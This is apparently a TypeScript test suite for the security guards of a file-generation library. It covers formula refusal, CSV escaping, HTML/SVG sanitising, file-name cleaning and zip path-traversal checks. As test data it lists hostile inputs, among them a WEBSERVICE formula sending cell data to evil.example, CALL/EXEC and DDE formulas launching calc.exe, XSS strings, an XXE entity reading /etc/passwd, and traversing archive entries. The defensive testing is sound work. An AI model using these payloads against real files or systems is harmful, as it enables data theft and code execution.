import { strToU8, unzipSync, zipSync } from 'fflate';
import { describe, expect, it } from 'vitest';
import { assertSafeSvg } from '../chart.js';
import { generateArtifact } from '../generate.js';
import { sanitizeHtmlFragment } from '../html.js';
import { safeFilename } from '../names.js';
import { validateArtifact } from '../validate.js';
import { checkFormula, csvSafe, safeSheetNames } from '../xlsx.js';
import { generateZip, safeEntryName } from '../zip.js';

const text = (bytes: Uint8Array) => new TextDecoder().decode(bytes);
const sheetOf = (rows: unknown[][]) => ({ kind: 'spreadsheet', sheets: [{ name: 's', columns: [{ header: 'a' }, { header: 'b', type: 'number' }], rows }] });

describe('spreadsheet formula guard', () => {
  it('accepts ordinary calculations', () => {
    expect(checkFormula('=SUM(B2:B5)')).toBe('SUM(B2:B5)');
    expect(checkFormula('IF(A1>0,"jah","ei")')).toBe('IF(A1>0,"jah","ei")');
    expect(checkFormula("'Tulud 2026'!B2*1.24")).toBe("'Tulud 2026'!B2*1.24");
    expect(checkFormula('CONCATENATE("a|b","[x]")')).toBe('CONCATENATE("a|b","[x]")'); // inside quotes is only text
  });

  it.each([
    ['WEBSERVICE("http://evil.example/?"&A1)'],
    ['HYPERLINK("http://evil.example","click")'],
    ['CALL("kernel32","WinExec","JCJ","calc.exe",0)'],
    ['REGISTER.ID("shell32","ShellExecuteA")'],
    ['EXEC("calc.exe")'],
    ['INFO("directory")'], // reveals a path of the computer that opens the file
    ['CELL("filename",A1)'], // reveals the file's full path
    ['INDIRECT("[other.xlsx]Sheet1!A1")'], // builds an external reference from text, past the "[" check
    ['indirect ("\\\\server\\share\\[b.xlsx]S!A1")'],
    ["cmd|' /C calc'!A0"],
    ['[Book2.xlsx]Sheet1!A1'],
    ["'\\\\server\\share\\[b.xlsx]S'!A1"],
    ['RTD("x",,"y")'],
    ['SUM(A1:A2'],
    ['"unclosed'],
    ['IMPORTXML("http://x","//a")'],
  ])('refuses %s', (formula) => {
    expect(() => checkFormula(formula)).toThrow(/refused/);
  });

  it('a refused formula stops the whole workbook rather than being written as something else', async () => {
    await expect(generateArtifact(sheetOf([['x', { formula: 'WEBSERVICE("http://a")' }]]), 'xlsx')).rejects.toMatchObject({ code: 'unsafe_formula' });
  });

  it('a string is never written as a formula, whatever it starts with', async () => {
    const out = await generateArtifact(sheetOf([['=1+1', '+2'], ['-cmd', '@SUM(A1)'], ['=HYPERLINK("http://x")', null]]), 'xlsx');
    const xml = text(unzipSync(out.bytes)['xl/worksheets/sheet1.xml']!);
    expect(xml).not.toContain('<f>');
    expect(xml).toContain('<t xml:space="preserve">=1+1</t>');
    expect(xml).toContain('<t xml:space="preserve">@SUM(A1)</t>');
    expect((await validateArtifact('xlsx', out.bytes)).ok).toBe(true);
  });

  it('CSV cells a spreadsheet would run are prefixed with an apostrophe', async () => {
    expect(csvSafe('=1+1')).toBe("'=1+1");
    expect(csvSafe('@SUM(A1)')).toBe("'@SUM(A1)");
    expect(csvSafe('tavaline')).toBe('tavaline');
    const csv = text((await generateArtifact(sheetOf([['=cmd|x', 5], ['+1', -3]]), 'csv')).bytes);
    expect(csv).toContain("'=cmd|x,5");
    expect(csv).toContain("'+1,-3"); // the number stays a number
    const raw = await generateArtifact({ kind: 'text', content: 'name,value\n=HYPERLINK("http://x"),1\n-5,2\n"@SUM(A1)",3\n' }, 'csv');
    expect(text(raw.bytes)).toBe('name,value\n\'=HYPERLINK("http://x"),1\n-5,2\n"\'@SUM(A1)",3\n');
    expect(raw.warnings.join(' ')).toMatch(/2 cell\(s\)/);
    expect((await validateArtifact('csv', raw.bytes)).ok).toBe(true);
  });

  it('makes sheet names valid and unique', () => {
    expect(safeSheetNames(['Tulud/2026', 'Tulud:2026', "'x'", '', 'a'.repeat(40)])).toEqual(['Tulud 2026', 'Tulud 2026 2', 'x', 'Sheet4', 'a'.repeat(31)]);
  });
});

describe('HTML and SVG', () => {
  it('removes scripts, handlers, frames, styles and remote resources, and keeps the text', () => {
    const dirty = `<h1 onclick="steal()">Tere</h1><script>alert(1)</script><p style="background:url(http://x/a.png)">õäöü <b>paks</b></p><img src="http://tracker.example/p.gif"><img src="data:image/png;base64,AAAA" alt="ok" onerror="x()"><iframe src="http://x"></iframe><a href="javascript:alert(1)">halb</a><a href="https://example.org/a?b=1&c=2">hea</a><svg><script>1</script></svg><style>@import url(http://x)</style><form action="http://x"><input name="p"></form><a href="jav&#x61;script:alert(1)">kaval</a>`;
    const clean = sanitizeHtmlFragment(dirty);
    expect(clean.html).toBe('<h1>Tere</h1><p>õäöü <b>paks</b></p><img><img src="data:image/png;base64,AAAA" alt="ok"><a rel="noopener noreferrer nofollow">halb</a><a href="https://example.org/a?b=1&amp;c=2" rel="noopener noreferrer nofollow">hea</a><a rel="noopener noreferrer nofollow">kaval</a>');
    expect(clean.removed).toEqual(expect.arrayContaining(['event handlers', '<script>', '<iframe>', 'inline styles', 'references to outside resources', 'unsafe links', '<form>']));
  });

  it('escapes what is not a tag and closes what was left open', () => {
    expect(sanitizeHtmlFragment('1 < 2 & "x" <b>bold').html).toBe('1 &lt; 2 &amp; &quot;x&quot; <b>bold</b>');
    expect(sanitizeHtmlFragment('<scr<script>ipt>alert(1)</script>').html).not.toMatch(/<script/i);
    expect(sanitizeHtmlFragment('<img src=x onerror=alert(1)//>').html).toBe('<img>');
    expect(sanitizeHtmlFragment('<p title="a" data-x="1" id="i" class="c">t</p>').html).toBe('<p title="a">t</p>');
  });

  it('a generated HTML file is a complete page that cannot run or load anything', async () => {
    const out = await generateArtifact({ kind: 'text', content: '<h2>Pealkiri</h2><script>fetch("http://x")</script><img src="//cdn.example/x.png">' }, 'html', { title: 'Raport' });
    const page = text(out.bytes);
    expect(page).toContain('<title>Raport</title>');
    expect(page).toContain("default-src 'none'");
    expect(page).not.toMatch(/<script|cdn\.example/);
    expect(out.warnings.join(' ')).toMatch(/removed from the HTML/);
    expect((await validateArtifact('html', out.bytes)).ok).toBe(true);
    expect((await validateArtifact('html', new TextEncoder().encode('<p onclick="x()">a</p>'))).ok).toBe(false);
  });

  it.each([
    ['<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'],
    ['<svg xmlns="http://www.w3.org/2000/svg" onload="x()"></svg>'],
    ['<svg xmlns="http://www.w3.org/2000/svg"><image href="http://x/a.png"/></svg>'],
    ['<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(http://x/#a)"/></svg>'],
    ['<svg xmlns="http://www.w3.org/2000/svg"><foreignObject><body/></foreignObject></svg>'],
    ['<!DOCTYPE svg [<!ENTITY x SYSTEM "file:///etc/passwd">]><svg xmlns="http://www.w3.org/2000/svg">&x;</svg>'],
    ['<svg xmlns="http://www.w3.org/2000/svg"><use href="file:///etc/passwd#a"/></svg>'],
    ['<html></html>'],
  ])('refuses the drawing %s', (svg) => {
    expect(() => assertSafeSvg(svg)).toThrow(/not allowed|not an SVG/);
  });

  it('an unsafe drawing or an unreadable image stops the document', async () => {
    await expect(generateArtifact({ kind: 'document', title: 't', blocks: [{ type: 'image', svg: '<svg xmlns="http://www.w3.org/2000/svg"><script/></svg>' }] }, 'docx')).rejects.toMatchObject({ code: 'unsafe_content' });
    await expect(generateArtifact({ kind: 'document', title: 't', blocks: [{ type: 'image', pngBase64: Buffer.from('MZ not an image').toString('base64') }] }, 'pdf')).rejects.toMatchObject({ code: 'unsafe_content' });
  });
});

describe('names and archives', () => {
  it('makes file names safe on every system and forces the real extension', () => {
    expect(safeFilename('../../etc/passwd', 'txt')).toBe('.._.._etc_passwd.txt'.replace(/^[. ]+/, ''));
    expect(safeFilename('C:\\Users\\x\\report.exe', 'docx')).toBe('C__Users_x_report.docx');
    expect(safeFilename('CON', 'txt')).toBe('_CON.txt');
    expect(safeFilename('  aruanne õäöü.pdf  ', 'pdf')).toBe('aruanne õäöü.pdf');
    expect(safeFilename('macro.xlsm', 'xlsx')).toBe('macro.xlsx');
    expect(safeFilename('...', 'md')).toBe('file.md');
    expect(safeFilename('a\u0000b\nc', 'txt')).toBe('abc.txt');
    expect(safeFilename('x'.repeat(400), 'txt').length).toBe(124);
  });

  it('flattens archive entry names so nothing can be unpacked outside the target folder', () => {
    expect(safeEntryName('../../evil.sh')).toBe('evil.sh');
    expect(safeEntryName('C:\\Windows\\system32\\x.dll')).toBe('x.dll');
    expect(safeEntryName('/etc/passwd')).toBe('passwd');
    expect(() => safeEntryName('../..')).toThrow(/not a usable file name/);
    const zip = generateZip([{ name: '../a.txt', bytes: strToU8('1') }, { name: 'sub/a.txt', bytes: strToU8('2') }, { name: 'A.TXT', bytes: strToU8('3') }]);
    expect(zip.names).toEqual(['a.txt', 'a (2).txt', 'A (3).TXT']);
    expect(Object.keys(unzipSync(zip.bytes))).toEqual(zip.names);
  });

  it('the validator refuses an archive with a traversing entry and an office file with a macro part', async () => {
    const evil = zipSync({ '../evil.txt': strToU8('x') });
    expect((await validateArtifact('zip', evil)).ok).toBe(false);
    const good = (await generateArtifact({ kind: 'spreadsheet', sheets: [{ name: 's', columns: [{ header: 'a' }], rows: [['1']] }] }, 'xlsx')).bytes;
    const withMacro = zipSync({ ...unzipSync(good), 'xl/vbaProject.bin': strToU8('macro') });
    const v = await validateArtifact('xlsx', withMacro);
    expect(v.checks.find((c) => c.name === 'no macros or embedded objects')?.ok).toBe(false);
    const files = unzipSync(good);
    const withLink = zipSync({ ...files, 'xl/_rels/workbook.xml.rels': strToU8(text(files['xl/_rels/workbook.xml.rels']!).replace('</Relationships>', '<Relationship Id="rId99" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/externalLinkPath" Target="http://evil.example/b.xlsx" TargetMode="External"/></Relationships>')) });
    expect((await validateArtifact('xlsx', withLink)).checks.find((c) => c.name === 'no external references')?.ok).toBe(false);
  });

  it('an archive needs a way to look its files up, and a missing file stops it', async () => {
    await expect(generateArtifact({ kind: 'zip', artifactIds: ['a'] }, 'zip')).rejects.toMatchObject({ code: 'invalid_spec' });
    await expect(generateArtifact({ kind: 'zip', artifactIds: ['a'] }, 'zip', { resolveArtifact: () => undefined })).rejects.toMatchObject({ code: 'not_found' });
  });
});
